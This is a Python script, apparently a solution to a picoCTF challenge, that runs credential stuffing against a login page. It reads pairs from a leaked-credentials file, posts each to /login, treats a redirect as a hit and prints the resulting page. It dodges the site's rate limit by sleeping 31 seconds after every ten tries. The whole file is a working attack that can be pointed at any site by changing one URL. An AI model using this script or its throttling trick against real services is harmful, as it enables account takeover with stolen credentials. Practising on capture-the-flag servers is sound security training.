import requests
import time

BASE = "http://candy-mountain.picoctf.net:57386"
CREDS = "creds-dump.txt"

s = requests.Session()

def parse(line):
    line = line.strip()
    if ";" in line:
        return line.split(";", 1)
    if ":" in line:
        return line.split(":", 1)
    if "," in line:
        return line.split(",", 1)
    return None, None

attempts_in_window = 0

with open(CREDS, "r", encoding="utf-8", errors="ignore") as f:
    for i, line in enumerate(f, 1):
        u, p = parse(line)
        if not u:
            continue

        r = s.post(
            f"{BASE}/login",
            data={"username": u, "password": p},
            allow_redirects=False,
        )

        attempts_in_window += 1

        if r.status_code in (301, 302):
            print(f"[+] Found creds: {u}:{p}")

            home = s.get(f"{BASE}/")
            print(home.text)
            break

        if "Rate Limited" in r.text:
            print(f"[!] Got rate limited at line {i}. Wait 120s and rerun.")
            break

        print(f"[-] Tried {i}: {u}:{p}")

        if attempts_in_window == 10:
            print("[*] Reached 10 attempts, waiting 31 seconds...")
            time.sleep(31)
            attempts_in_window = 0
